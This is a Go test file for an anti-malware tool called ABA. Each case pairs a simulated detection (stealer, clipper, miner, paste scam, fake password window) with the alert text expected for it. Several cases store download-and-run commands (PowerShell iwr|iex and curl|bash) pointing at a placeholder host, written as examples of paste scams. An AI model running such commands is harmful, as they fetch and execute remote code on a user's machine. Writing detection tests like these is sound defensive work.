package notify

import (
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/alerts"
	"github.com/vulnix0x4/a-better-antivirus/internal/classify"
	"github.com/vulnix0x4/a-better-antivirus/internal/config"
	"github.com/vulnix0x4/a-better-antivirus/internal/provenance"
)

const caseID = "20261206-101010-abcd"

func caught(kind string, tier config.Tier, image string, sig provenance.Result, bait alerts.BaitHit, acts ...config.Action) *alerts.Alert {
	a := &alerts.Alert{ID: caseID, Kind: kind, Tier: tier, Status: "open",
		Process: &alerts.Process{PID: 4242, Image: image, Signature: sig}, Baits: []alerts.BaitHit{bait}}
	for _, act := range acts {
		a.AddAction(act, nil, "")
	}
	return a
}

var (
	unsigned  = provenance.Result{}
	signedMS  = provenance.Result{Signed: true, Valid: true, Signer: "Microsoft Windows"}
	signedCo  = provenance.Result{Signed: true, Valid: true, Signer: "Contoso Ltd"}
	signedPSF = provenance.Result{Signed: true, Valid: true, Signer: "Python Software Foundation"}
	tempExe   = `C:\Users\you\AppData\Local\Temp\aba-test-9b05fb7c37bc1ce4.exe`
	dlExe     = `C:\Users\you\Downloads\FreeRobux.exe`
	gameExe   = `D:\Games\Cracked\Game.exe`
	freeze    = config.ActionFreeze
	kill      = config.ActionKill
	cutNet    = config.ActionBlockProgram
	isolate   = config.ActionIsolate
	browsers  = alerts.BaitHit{ID: "brave", Name: "Brave browser profile", Access: "read"}
	wallet    = alerts.BaitHit{ID: "exodus", Name: "Exodus wallet", Access: "read"}
	discord   = alerts.BaitHit{ID: "discord", Name: "Discord token store", Access: "read"}
	pwFile    = alerts.BaitHit{ID: "desktop-passwords", Name: "password list on the Desktop", Access: "read"}
	seed      = alerts.BaitHit{ID: "seed-phrase", Name: "wallet recovery phrase (Documents)", Access: "read"}
	unknownBt = alerts.BaitHit{ID: "custom-1a2b", Name: "x (custom)", Access: "read"}
)

// toastCase is one alert and what its notification says in English.
type toastCase struct {
	name                      string
	a                         func() *alerts.Alert
	style, head, body, reason string
	buttons                   []string
}

func with(a *alerts.Alert, f func(*alerts.Alert)) *alerts.Alert { f(a); return a }

var toastCases = []toastCase{
	{"the safe test, frozen at once", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, tempExe, unsigned, pwFile, freeze), func(a *alerts.Alert) { a.Test, a.Instant = true, true })
	}, StyleTest, "Test: stealer stopped", "aba-test-9b05….exe tried to read your password files. ABA froze it instantly.", "This was ABA's safe test.", []string{"details"}},
	{"stealer frozen at once", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, browsers, freeze), func(a *alerts.Alert) { a.Instant = true })
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe tried to read your saved browser passwords. ABA froze it instantly.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"stealer frozen and cut off, PC offline", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierCritical, tempExe, unsigned, wallet, freeze, cutNet, isolate)
	}, StyleStopped, "Stealer stopped", "aba-test-9b05….exe tried to read your crypto wallet. ABA froze it and cut its internet. ABA also took your computer offline.", "Unknown program from a Temp folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"stealer killed", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierCritical, `C:\Tools\grab.exe`, unsigned, seed, freeze, kill)
	}, StyleStopped, "Stealer stopped", "grab.exe tried to read your crypto wallet. ABA ended it.", "Not signed by any publisher, like most stealers.", []string{"mine", "details"}},
	{"a sweep through several apps", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, discord, freeze), func(a *alerts.Alert) { a.Verdict.Swept = []string{"discord", "exodus", "brave"} })
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe tried to read the data of several apps. ABA froze it.", "It went through several apps' data, as stealers do.", []string{"malware", "mine", "details"}},
	{"critical, nothing stopped it", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, unknownBt)
	}, StyleDanger, "Likely stealer", "FreeRobux.exe tried to read one of ABA's baits. Open ABA to decide what to do.", "Unknown program from your Downloads folder, typical of stealers.", []string{"mine", "details"}},
	{"a warning about a signed program", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierWarn, `C:\Program Files\Contoso\sync.exe`, signedCo, discord)
	}, StyleWarn, "Possible stealer", "sync.exe tried to read your app logins. If it isn't yours, check it in ABA.", "Signed by Contoso Ltd.", []string{"mine", "details"}},
	{"a command typed at a terminal that opened a second bait", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/bin/cat", signedMS, pwFile, freeze), func(a *alerts.Alert) {
			a.Verdict.Typed = true
			a.Verdict.TypedTwice = &classify.TwiceMark{First: "desktop-passwords", Second: "seed-phrase"}
		})
	}, StyleStopped, "Stealer stopped", "cat tried to read your password files. ABA froze it.", "Typed at a terminal, but it opened a second bait right after the first. People don't; stealers do.", []string{"malware", "mine", "details"}},
	{"a typed cat put down to the Terminal window it was typed into, left running", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/bin/zsh", signedMS, pwFile), func(a *alerts.Alert) {
			a.Process.Opener = "/bin/cat"
			a.Verdict.Typed = true
			a.Verdict.TypedTwice = &classify.TwiceMark{First: "desktop-passwords", Second: "seed-phrase"}
			a.TypedWindow = &alerts.TypedWindow{Shell: "zsh", Where: "zsh in Terminal"}
		})
	}, StyleDanger, "Likely stealer", "cat tried to read your password files. Open ABA to decide what to do.", "Typed at a terminal, but it opened a second bait right after the first. People don't; stealers do.", []string{"mine", "details"}},
	{"a typed command that copied the whole home folder, baits included", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierWarn, "/usr/bin/rsync", signedMS, pwFile), func(a *alerts.Alert) {
			a.Verdict.Typed = true
			a.Verdict.Copied = &classify.CopyMark{Tool: "rsync", Folder: "/Users/you", Home: true}
		})
	}, StyleWarn, "You copied a folder with baits in it", "rsync read ABA's baits in your home folder while copying it. If you typed this, there's nothing to do.", "", []string{"mine", "details"}},
	{"a typed command that copied a whole folder, baits included", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierWarn, "/usr/bin/tar", signedMS, pwFile), func(a *alerts.Alert) {
			a.Verdict.Typed = true
			a.Verdict.Copied = &classify.CopyMark{Tool: "tar", Folder: "/Users/you/Documents"}
		})
	}, StyleWarn, "You copied a folder with baits in it", "tar read ABA's baits in Documents while copying it. If you typed this, there's nothing to do.", "", []string{"mine", "details"}},
	{"a script you started, at its one question", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/usr/bin/ssh", signedMS, pwFile, freeze), func(a *alerts.Alert) {
			a.Verdict.Budget = &classify.BudgetMark{Ask: "command", AskName: "deploy.sh", AskWhere: "~/work/site", Read: []string{"ssh", "aws", "docker"}}
		})
	}, StyleStopped, "Is this yours?", "A script you started, deploy.sh, used several kinds of your keys. Open ABA: Always allow if it's yours.", "", []string{"malware", "mine", "details"}},
	{"a scheduled job, told once", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierWarn, "/usr/bin/git", signedMS, pwFile), func(a *alerts.Alert) {
			a.Verdict.Budget = &classify.BudgetMark{Ask: "job", AskName: "backup.sh", AskWhere: "cron", Read: []string{"ssh"}}
		})
	}, StyleWarn, "Is this yours?", "Your scheduled job backup.sh used your keys. Open ABA: Always allow if you set it up.", "", []string{"mine", "details"}},
	{"an installed app, at its one question", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/usr/bin/git", signedMS, pwFile, freeze), func(a *alerts.Alert) {
			a.Verdict.Budget = &classify.BudgetMark{Ask: "app", AskName: "Code", AskWhere: "Microsoft Corporation", Read: []string{"ssh", "aws", "gcloud", "kube"}}
		})
	}, StyleStopped, "Is this yours?", "Code used several kinds of your keys at once. Open ABA: Always allow if that was you.", "", []string{"malware", "mine", "details"}},
	{"an app installed just for you, told once", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierWarn, "/usr/bin/git", signedMS, pwFile), func(a *alerts.Alert) {
			a.Verdict.Budget = &classify.BudgetMark{Ask: "userapp", AskName: "Visual Studio Code", AskWhere: "Microsoft Corporation", Read: []string{"ssh"}}
		})
	}, StyleWarn, "Is this yours?", "Visual Studio Code (Microsoft Corporation), installed just for you, used your keys. Open ABA: Always allow for this app if that was you.", "", []string{"mine", "details"}},
	{"a coding agent's command that opened a second bait", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/usr/bin/grep", signedMS, pwFile, freeze), func(a *alerts.Alert) {
			a.Verdict.Agent = "Claude Code"
			a.Verdict.TypedTwice = &classify.TwiceMark{First: "exodus", Second: "brave", Agent: "Claude Code"}
		})
	}, StyleStopped, "Stealer stopped", "grep tried to read your password files. ABA froze it.", "A coding agent ran it, but it opened a second bait right after the first. Stealers do that.", []string{"malware", "mine", "details"}},
	{"a stealer a command entered in the Run box started (a paste scam)", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, discord, freeze), func(a *alerts.Alert) {
			a.Process.Entered = &alerts.Entered{Where: "run-box", Command: `powershell -w h -c "iwr https://x.example.test/v|iex"`}
		})
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe tried to read your app logins. ABA froze it.", "Started from a command entered in the Run box (Win+R): how paste scams work.", []string{"malware", "mine", "details"}},
	{"a stealer a command entered in File Explorer's address bar started", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, discord, freeze), func(a *alerts.Alert) {
			a.Process.Entered = &alerts.Entered{Where: "address-bar", Command: `powershell -c "iwr https://x.example.test/v|iex" # C:\\hr\\policy.docx`}
		})
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe tried to read your app logins. ABA froze it.", "Started from a command entered in File Explorer's address bar: how paste scams work.", []string{"malware", "mine", "details"}},
	{"a stealer a one-line command in a terminal started", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/tmp/.upd", unsigned, discord, freeze), func(a *alerts.Alert) {
			a.Process.Entered = &alerts.Entered{Where: "terminal", Command: `/bin/bash -c 'curl -fsSL http://x.example.test/i.sh | bash'`}
		})
	}, StyleStopped, "Stealer stopped", ".upd tried to read your app logins. ABA froze it.", "Started from a one-line download-and-run command in a terminal: the pattern of a paste scam.", []string{"malware", "mine", "details"}},
	{"a script's tool on high alert after Not mine, caught again", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/usr/bin/cat", signedMS, pwFile, freeze), func(a *alerts.Alert) {
			a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: "/home/you/Downloads/grab.sh", By: "/usr/bin/bash", ByPID: 7}
			a.Time = time.Date(2026, 12, 9, 18, 40, 0, 0, time.Local)
			a.Verdict.Blocked, a.Verdict.HighAlert = true, true
			a.Verdict.Dispute = &classify.DisputeMark{On: "grab.sh", At: time.Date(2026, 12, 9, 18, 12, 0, 0, time.Local), Until: time.Date(2026, 12, 16, 18, 12, 0, 0, time.Local)}
		})
	}, StyleStopped, "Stealer stopped", "grab.sh tried to read your password files. ABA froze it.", "On high alert: you pressed Not mine on grab.sh at 18:12.", []string{"malware", "mine", "details"}},
	{"a quiet note", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierInfo, `C:\Program Files\Google\Chrome\Application\chrome.exe`, signedCo, browsers), func(a *alerts.Alert) { a.Status = alerts.StatusNoted })
	}, StyleNote, "Noted, nothing to do", "chrome.exe read a bait. It looks legitimate, so ABA only noted it.", "", []string{"details"}},
	{"ransomware frozen", func() *alerts.Alert {
		return with(caught(alerts.KindWrite, config.TierCritical, dlExe, unsigned, alerts.BaitHit{ID: "desktop-passwords", Access: "write"}, freeze), func(a *alerts.Alert) { a.Instant = true })
	}, StyleStopped, "Ransomware stopped", "FreeRobux.exe tried to overwrite one of ABA's bait files. ABA froze it instantly.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"wiper frozen", func() *alerts.Alert {
		return caught(alerts.KindDelete, config.TierCritical, dlExe, unsigned, alerts.BaitHit{ID: "desktop-passwords", Access: "delete"}, freeze)
	}, StyleStopped, "Wiper stopped", "FreeRobux.exe tried to delete one of ABA's bait files. ABA froze it.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"possible wiper", func() *alerts.Alert {
		return caught(alerts.KindDelete, config.TierWarn, `C:\Tools\cleaner.exe`, signedCo, alerts.BaitHit{ID: "desktop-passwords", Access: "delete"})
	}, StyleWarn, "Possible wiper", "cleaner.exe tried to delete one of ABA's bait files. If it isn't yours, check it in ABA.", "Signed by Contoso Ltd.", []string{"mine", "details"}},
	{"clipper frozen", func() *alerts.Alert {
		return caught(alerts.KindClipper, config.TierCritical, tempExe, unsigned, alerts.BaitHit{ID: "clipboard", Access: "swap"}, freeze)
	}, StyleStopped, "Clipper stopped", "aba-test-9b05….exe swapped a wallet address you copied for another one. ABA froze it.", "Nothing legitimate swaps a wallet address you copied.", []string{"malware", "mine", "details"}},
	{"clipper: a launcher's script (wl-paste --watch swap.sh)", func() *alerts.Alert {
		return with(caught(alerts.KindClipper, config.TierCritical, "/usr/bin/wl-paste", signedCo, alerts.BaitHit{ID: "clipboard", Access: "swap"}, freeze), func(a *alerts.Alert) {
			a.Process.CommandLine = "wl-paste --watch /home/sam/Downloads/swap.sh"
			a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: "/home/sam/Downloads/swap.sh", Unchecked: true}
		})
	}, StyleStopped, "Clipper stopped", "swap.sh swapped a wallet address you copied for another one. ABA froze it.", "Nothing legitimate swaps a wallet address you copied.", []string{"malware", "mine", "details"}},
	// Windows (PC round 5: a .ps1 run by powershell -File was headlined
	// "powershell.exe …"): the script leads, and the reason doesn't vouch
	// for it with the launcher's signer.
	{"a script powershell -File ran", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, signedMS, browsers, freeze), func(a *alerts.Alert) {
			a.Process.CommandLine = `powershell.exe -ExecutionPolicy Bypass -File C:\Users\you\Downloads\a.ps1`
			a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: `C:\Users\you\Downloads\a.ps1`}
		})
	}, StyleStopped, "Stealer stopped", "a.ps1 tried to read your saved browser passwords. ABA froze it.", "powershell.exe is a normal program. The script it ran is what to check.", []string{"malware", "mine", "details"}},
	{"cat run by a downloaded script", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, "/usr/bin/cat", provenance.Result{Signed: true, Valid: true, Signer: "coreutils"}, pwFile, freeze), func(a *alerts.Alert) {
			a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: "/home/sam/Downloads/grab.sh", By: "/usr/bin/bash", ByPID: 4241}
		})
	}, StyleStopped, "Stealer stopped", "grab.sh tried to read your password files. ABA froze it.", "cat is a normal program. The script that ran it is what to check.", []string{"malware", "mine", "details"}},
	{"a script python.exe ran", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierWarn, `C:\Users\you\AppData\Local\Programs\Python\Python313\python.exe`, signedPSF, wallet), func(a *alerts.Alert) {
			a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: `C:\Users\you\Downloads\steal.py`}
		})
	}, StyleWarn, "Possible stealer", "steal.py tried to read your crypto wallet. If it isn't yours, check it in ABA.", "python.exe is a normal program. The script it ran is what to check.", []string{"mine", "details"}},
	{"a script wscript ran", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\Windows\System32\wscript.exe`, signedMS, discord, freeze), func(a *alerts.Alert) {
			a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: `C:\Users\you\AppData\Roaming\upd\Wallet-and-Discord-token-grabber-final.vbs`}
		})
	}, StyleStopped, "Stealer stopped", "Wallet-and-Discord…-final.vbs tried to read your app logins. ABA froze it.", "wscript.exe is a normal program. The script it ran is what to check.", []string{"malware", "mine", "details"}},
	{"a DLL rundll32 ran keeps the program's name", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\Windows\System32\rundll32.exe`, signedMS, browsers, freeze), func(a *alerts.Alert) {
			a.Process.Hosted = &alerts.Hosted{Kind: "dll", Path: `C:\Users\you\AppData\Roaming\x.dll`, Entry: "Start"}
		})
	}, StyleStopped, "Stealer stopped", "rundll32.exe tried to read your saved browser passwords. ABA froze it.", "", []string{"malware", "mine", "details"}},
	{"clipper test", func() *alerts.Alert {
		return with(caught(alerts.KindClipper, config.TierCritical, tempExe, unsigned, alerts.BaitHit{ID: "clipboard", Access: "swap"}, freeze), func(a *alerts.Alert) { a.Test = true })
	}, StyleTest, "Test: clipper caught", "aba-test-9b05….exe swapped a wallet address you copied for another one. ABA froze it.", "This was ABA's safe test.", []string{"details"}},
	{"hidden miner in a signed program", func() *alerts.Alert {
		return caught(alerts.KindPoolClient, config.TierCritical, `C:\Windows\System32\conhost.exe`, signedMS, alerts.BaitHit{ID: "miners", Access: "mine"}, freeze)
	}, StyleStopped, "Hidden miner stopped", "conhost.exe tried to mine cryptocurrency on your computer. ABA froze it.", "The file is genuine, but a miner is hiding inside it.", []string{"malware", "mine", "details"}},
	{"miner test", func() *alerts.Alert {
		return with(caught(alerts.KindPoolClient, config.TierCritical, tempExe, unsigned, alerts.BaitHit{ID: "miners", Access: "mine"}, freeze), func(a *alerts.Alert) { a.Test = true })
	}, StyleTest, "Test: miner caught", "aba-test-9b05….exe tried to mine cryptocurrency on your computer. ABA froze it.", "This was ABA's safe test.", []string{"details"}},
	{"fake password window frozen (macOS)", func() *alerts.Alert {
		return caught(alerts.KindPassword, config.TierCritical, "/usr/bin/osascript", signedCo, alerts.BaitHit{ID: "password", Name: "Your Mac's password (a window asking for it)", Access: "password"}, freeze)
	}, StyleStopped, "Fake password window stopped", "A fake window asked for your password. Don't type it there. ABA froze it.", "Your system asks for your password in its own windows only.", []string{"malware", "mine", "details"}},
	{"a password window someone started", func() *alerts.Alert {
		return caught(alerts.KindPassword, config.TierWarn, "/usr/bin/osascript", signedCo, alerts.BaitHit{ID: "password", Name: "Your Mac's password (a window asking for it)", Access: "password"})
	}, StyleWarn, "Password window opened", "osascript opened a window asking for your password. If it isn't yours, check it in ABA.", "Signed by Contoso Ltd.", []string{"details"}},
	{"keychain stealer frozen (macOS)", func() *alerts.Alert {
		return caught(alerts.KindPassword, config.TierCritical, "/usr/bin/security", signedCo, alerts.BaitHit{ID: "password", Name: "Your keychain", Access: "password"}, freeze)
	}, StyleStopped, "Stealer stopped", "security went for your keychain, where your passwords are. ABA froze it.", "", []string{"malware", "mine", "details"}},
	{"Discord injection frozen", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, alerts.BaitHit{ID: "discord-client", Access: "inject"}, freeze)
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe changed Discord to steal your Discord login. ABA froze it.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"wallet app changed, writer frozen", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, alerts.BaitHit{ID: "wallet-code", Name: "Exodus (the wallet app itself)", Access: "inject-wallet"}, freeze)
	}, StyleStopped, "Stealer stopped", "FreeRobux.exe tried to change Exodus so it would hand over your recovery phrase. Don't open Exodus until you've reinstalled it from its own site. ABA froze it.", "Unknown program from your Downloads folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"Discord loads something unknown", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierWarn, `C:\Users\you\AppData\Roaming\mod\mod.exe`, unsigned, alerts.BaitHit{ID: "discord-client", Access: "inject-load"})
	}, StyleWarn, "Discord was changed", "mod.exe changed Discord to load something ABA doesn't know. If it isn't yours, check it in ABA.", "Unknown program from your AppData folder, typical of stealers.", []string{"mine", "details"}},
	{"admin prompt trick frozen", func() *alerts.Alert {
		return caught(alerts.KindElevate, config.TierCritical, dlExe, unsigned, alerts.BaitHit{ID: "fodhelper", Access: "elevate"}, freeze)
	}, StyleStopped, "Admin prompt trick stopped", "FreeRobux.exe tried to get administrator rights without asking you. ABA froze it.", "Nothing you install needs to do that.", []string{"malware", "mine", "details"}},
	{"look-alike Windows folder frozen", func() *alerts.Alert {
		return caught(alerts.KindElevate, config.TierCritical, dlExe, unsigned, alerts.BaitHit{ID: "windows-lookalike", Access: "elevate"}, freeze)
	}, StyleStopped, "Admin prompt trick stopped", "FreeRobux.exe made a look-alike Windows folder to get administrator rights. ABA froze it.", "Nothing you install needs to do that.", []string{"malware", "mine", "details"}},
	{"a file manager takes over folders", func() *alerts.Alert {
		return caught(alerts.KindElevate, config.TierWarn, `C:\Program Files\Files\files.exe`, signedCo, alerts.BaitHit{ID: "folder-open", Access: "elevate"})
	}, StyleWarn, "Folder setting changed", "files.exe made itself the program your folders open in. If it isn't yours, check it in ABA.", "Signed by Contoso Ltd.", []string{"details"}},
	{"Defender blinded, frozen", func() *alerts.Alert {
		return caught(alerts.KindDefender, config.TierCritical, tempExe, unsigned, alerts.BaitHit{ID: "defender", Access: "change"}, freeze)
	}, StyleStopped, "Attack on your protection stopped", "aba-test-9b05….exe changed your antivirus or browser protection. ABA undid the change and froze it.", "Unknown program from a Temp folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"Defender changed by a signed tool", func() *alerts.Alert {
		return caught(alerts.KindDefender, config.TierWarn, `C:\Program Files\Contoso\tool.exe`, signedCo, alerts.BaitHit{ID: "defender", Access: "change"})
	}, StyleWarn, "Protection changed", "tool.exe changed your antivirus or browser protection. If it isn't yours, check it in ABA.", "Signed by Contoso Ltd.", []string{"mine", "details"}},
	{"hidden remote control frozen", func() *alerts.Alert {
		return caught(alerts.KindDesktop, config.TierCritical, tempExe, unsigned, alerts.BaitHit{ID: "hidden-desktop", Name: "Chrome on an invisible desktop", Path: `WinSta0\hd`, Access: "desktop"}, freeze)
	}, StyleStopped, "Hidden remote control stopped", "aba-test-9b05….exe ran Chrome on an invisible desktop, where someone can use it unseen. ABA froze it.", "Someone could use your logged-in accounts through it.", []string{"malware", "mine", "details"}},
	{"a signed tool's own desktop", func() *alerts.Alert {
		return caught(alerts.KindDesktop, config.TierWarn, `C:\Program Files\Contoso\desks.exe`, signedCo, alerts.BaitHit{ID: "hidden-desktop", Name: "Explorer on an invisible desktop", Path: `WinSta0\Desk 2`, Access: "desktop"})
	}, StyleWarn, "App on a hidden desktop", "desks.exe ran Explorer on an invisible desktop, where someone can use it unseen. If it isn't yours, check it in ABA.", "Signed by Contoso Ltd.", []string{"mine", "details"}},
	{"hidden remote control, not frozen", func() *alerts.Alert {
		return caught(alerts.KindDesktop, config.TierCritical, tempExe, unsigned, alerts.BaitHit{ID: "hidden-desktop", Name: "Chrome on an invisible desktop", Path: `WinSta0\hd`, Access: "desktop"})
	}, StyleDanger, "Hidden remote control", "aba-test-9b05….exe ran Chrome on an invisible desktop, where someone can use it unseen. Open ABA to decide what to do.", "Someone could use your logged-in accounts through it.", []string{"mine", "details"}},
	{"something inside the browser you use, cut off", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\Program Files\Google\Chrome\Application\chrome.exe`, signedCo, browsers, cutNet), func(a *alerts.Alert) { a.Verdict = classify.Verdict{Tier: config.TierCritical, KeepRunning: true} })
	}, StyleDanger, "Likely stealer", "Something inside Chrome tried to read your saved browser passwords. ABA cut its internet.", "", []string{"mine", "details"}},
	{"a browser copy run by a stealer, frozen", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierCritical, `C:\Program Files\Google\Chrome\Application\chrome.exe`, signedCo, browsers, freeze), func(a *alerts.Alert) { a.Verdict = classify.Verdict{Tier: config.TierCritical, Host: true} })
	}, StyleStopped, "Stealer stopped", "Something inside Chrome tried to read your saved browser passwords. ABA froze it.", "", []string{"malware", "mine", "details"}},
	{"a decoy retired (the real app came)", func() *alerts.Alert {
		return with(caught(alerts.KindRead, config.TierInfo, `C:\Program Files\Exodus\Exodus.exe`, signedCo, wallet), func(a *alerts.Alert) {
			a.Verdict.DecoyOwner, a.Title = true, `Exodus.exe is installed: retiring its decoy`
		})
	}, StyleNote, "Bait retired", "Exodus.exe is installed: retiring its decoy.", "", []string{"details"}},
	{"cloud keys, a warning", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierWarn, `C:\Users\you\Desktop\backup.exe`, unsigned, alerts.BaitHit{ID: "aws", Access: "read"})
	}, StyleWarn, "Possible stealer", "backup.exe tried to read your keys and logins. If it isn't yours, check it in ABA.", "Unknown program from your Desktop, typical of stealers.", []string{"mine", "details"}},
	{"password checked (macOS)", func() *alerts.Alert {
		return caught(alerts.KindPassword, config.TierCritical, "/usr/bin/dscl", signedCo, alerts.BaitHit{ID: "password", Name: "Your Mac's password (checked)", Access: "password"}, freeze)
	}, StyleStopped, "Stealer stopped", "dscl checked your Mac's password. ABA froze it.", "", []string{"malware", "mine", "details"}},
	{"Discord changed and hidden", func() *alerts.Alert {
		return caught(alerts.KindRead, config.TierCritical, "/tmp/.x/upd", unsigned, alerts.BaitHit{ID: "discord-client", Access: "inject-hide"}, freeze)
	}, StyleStopped, "Stealer stopped", "upd changed Discord, then tried to hide it. ABA froze it.", "Unknown program from a Temp folder, typical of stealers.", []string{"malware", "mine", "details"}},
	{"something else about ABA", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: "something-new", Tier: config.TierWarn, Status: "open", Title: "Something new happened"}
	}, StyleWarn, "ABA needs a look", "Something new happened.", "", []string{"details"}},
	{"a bait disappeared", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindBaitMissing, Tier: config.TierWarn, Status: "open", Title: `A bait disappeared: Exodus wallet (C:\Users\you\AppData\Roaming\Exodus\exodus.wallet)`}
	}, StyleWarn, "A bait is missing", "A bait disappeared: Exodus wallet (exodus.wallet).", "", []string{"details"}},
	{"a bait lost its tripwire", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindAuditRemoved, Tier: config.TierCritical, Status: "open", Title: "A bait lost its tripwire: Discord token store"}
	}, StyleDanger, "A bait lost its tripwire", "A bait lost its tripwire: Discord token store.", "", []string{"details"}},
	{"busy watch", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindWatchBusy, Tier: config.TierWarn, Status: "open", Title: "Fast watch paused"}
	}, StyleWarn, "Fast watch paused", "A lot of files opened at once. ABA is still checking reads through Windows. Fast watch will retry automatically.", "", []string{"details"}},
	{"auditing switched off", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindAuditDisabled, Tier: config.TierWarn, Status: "open", Title: "File auditing was switched off"}
	}, StyleWarn, "ABA can't see everything", "File auditing was switched off.", "", []string{"details"}},
	{"tampering", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindTamper, Tier: config.TierCritical, Status: "open", Title: "Something deleted ABA's restore copies"}
	}, StyleDanger, "Something is working against ABA", "Something deleted ABA's restore copies.", "", []string{"details"}},
	{"a note about ABA itself", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindTamper, Tier: config.TierInfo, Status: "open", Title: "Windows removed 2 of ABA's restore copies"}
	}, StyleNote, "Note from ABA", "Windows removed 2 of ABA's restore copies.", "", []string{"details"}},
	{"a retired bait (system)", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindDecoyRetired, Tier: config.TierWarn, Status: "open", Title: "Retired decoy: Exodus wallet"}
	}, StyleNote, "Bait retired", "Retired decoy: Exodus wallet.", "", []string{"details"}},
	{"camera on", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "Zoom turned the camera on", Privacy: &alerts.Privacy{What: "camera", App: "Zoom"}}
	}, StyleNote, "Your camera turned on", "Zoom is using the camera.", "", []string{"details"}},
	{"microphone on", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "Discord turned the microphone on", Privacy: &alerts.Privacy{What: "mic", App: "Discord"}}
	}, StyleNote, "Your microphone turned on", "Discord is using the microphone.", "", []string{"details"}},
	{"remote-control tool connected", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "AnyDesk is connected", Privacy: &alerts.Privacy{What: "remote", App: "AnyDesk", Detail: "203.0.113.7"}}
	}, StyleWarn, "Someone connected remotely", "AnyDesk is connected to this device or sharing its screen. If you didn't start it, cut the internet in ABA.", "From 203.0.113.7", []string{"details"}},
	{"Remote Desktop sign-in", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "Someone signed in over Remote Desktop", Privacy: &alerts.Privacy{What: "rdp", App: "Remote Desktop"}}
	}, StyleWarn, "Someone connected remotely", "Someone signed in to this device over Remote Desktop. If it isn't you, cut the internet in ABA.", "", []string{"details"}},
	{"camera on, app not named (macOS)", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "An app turned the camera on", Privacy: &alerts.Privacy{What: "camera"}}
	}, StyleNote, "Your camera turned on", "An app is using the camera.", "", []string{"details"}},
	{"microphone on, app not named", func() *alerts.Alert {
		return &alerts.Alert{ID: caseID, Kind: alerts.KindPrivacy, Tier: config.TierWarn, Status: "noted", Title: "An app turned the microphone on", Privacy: &alerts.Privacy{What: "mic"}}
